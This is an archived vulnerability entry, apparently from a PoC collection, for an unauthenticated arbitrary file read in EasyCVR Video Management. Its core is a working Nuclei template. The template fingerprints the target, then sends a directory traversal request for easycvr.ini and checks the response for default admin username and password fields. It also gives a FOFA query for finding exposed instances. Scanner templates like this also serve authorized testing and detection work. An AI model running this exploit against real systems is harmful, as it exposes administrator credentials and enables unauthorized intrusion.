---
title: 'easycvr-arbitrary-file-read: EasyCVR Video Management - Arbitrary File Read'
cve: ''
severity: 高危
type: ''
vendor: ''
product: EasyCVR Video Management
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/easycvr-arbitrary-file-read.yaml
biupoc_url: https://poc.biu.life/ti/asmoom3zA-VBBF-9QcfBiSix_7PkEbl0_CfbRK6gq6Kn2yWAEt7iWYddw5x0ubGJmaBSX8Y4VDOgdpB5YZFoyUXvD8PrfQP03qr0E4Vol2-6ga6IEWPgAnDE
references:
- https://pentest-tools.com/vulnerabilities-exploits/easycvr-video-management-arbitrary-file-read_26007
- https://s4e.io/tools/easycvr-video-management-arbitrary-file-read-vulnerability
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.1.1
- https://mp.weixin.qq.com/s?__biz=MzkyNDY3MTY3MA==&mid=2247486259&idx=1&sn=dd51ca8df3aa1533144b975b9bec3086
---

# easycvr-arbitrary-file-read: EasyCVR Video Management - Arbitrary File Read

> 数据来源：[BiuPoC](https://poc.biu.life/ti/asmoom3zA-VBBF-9QcfBiSix_7PkEbl0_CfbRK6gq6Kn2yWAEt7iWYddw5x0ubGJmaBSX8Y4VDOgdpB5YZFoyUXvD8PrfQP03qr0E4Vol2-6ga6IEWPgAnDE) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：EasyCVR Video Management
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The EasyCVR-video management platform taillog interface has an arbitrary file read vulnerability. Unauthenticated attackers can use this vulnerability to read important system files (such as database configuration files, system configuration files), database configuration files, etc., which puts the website in an extremely insecure state.

## PoC

```yaml
id: easycvr-arbitrary-file-read

info:
  name: EasyCVR Video Management - Arbitrary File Read
  author: s4e-io
  severity: high
  description: |
    The EasyCVR-video management platform taillog interface has an arbitrary file read vulnerability. Unauthenticated attackers can use this vulnerability to read important system files (such as database configuration files, system configuration files), database configuration files, etc., which puts the website in an extremely insecure state.
  remediation: |
    Ensure that the application does not allow directory traversal or access to sensitive files through web requests. Implement proper input validation and restrict access to critical files.
  reference:
    - https://mp.weixin.qq.com/s?__biz=MzkyNDY3MTY3MA==&mid=2247486259&idx=1&sn=dd51ca8df3aa1533144b975b9bec3086
  metadata:
    verified: true
    max-request: 2
    fofa-query: icon_hash="458134656"
  tags: easycvr,unauth,lfi,vuln

flow: http(1) && http(2)

http:
  - raw:
      - |
        GET / HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: dsl
        dsl:
          - 'contains(body, "<title>EasyCVR")'
          - "status_code == 200"
        condition: and
        internal: true

  - raw:
      - |
        GET /taillog/oxsecl/..\easycvr.ini HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: dsl
        dsl:
          - 'contains_all(body, "default_admin_user", "default_admin_password")'
          - 'contains(content_type, "text/plain")'
          - "status_code == 200"
        condition: and
# digest: 4a0a00473045022100b7b0eb7209f001de1d23e0cce3f62a70fa2c64afe7786a8dd4559b94cc9e811402200de38b4e159afd97a8ecfa00a92d28e247df186d4457c76cbbea60df296ee6b6:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_easycvr-arbitrary-file-read-easycvr-video-management-arbitrary-file-read.yaml`](../../pocs/2025/2025_easycvr-arbitrary-file-read-easycvr-video-management-arbitrary-file-read.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/easycvr-arbitrary-file-read.yaml
- https://pentest-tools.com/vulnerabilities-exploits/easycvr-video-management-arbitrary-file-read_26007
- https://s4e.io/tools/easycvr-video-management-arbitrary-file-read-vulnerability
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.1.1
- https://mp.weixin.qq.com/s?__biz=MzkyNDY3MTY3MA==&mid=2247486259&idx=1&sn=dd51ca8df3aa1533144b975b9bec3086
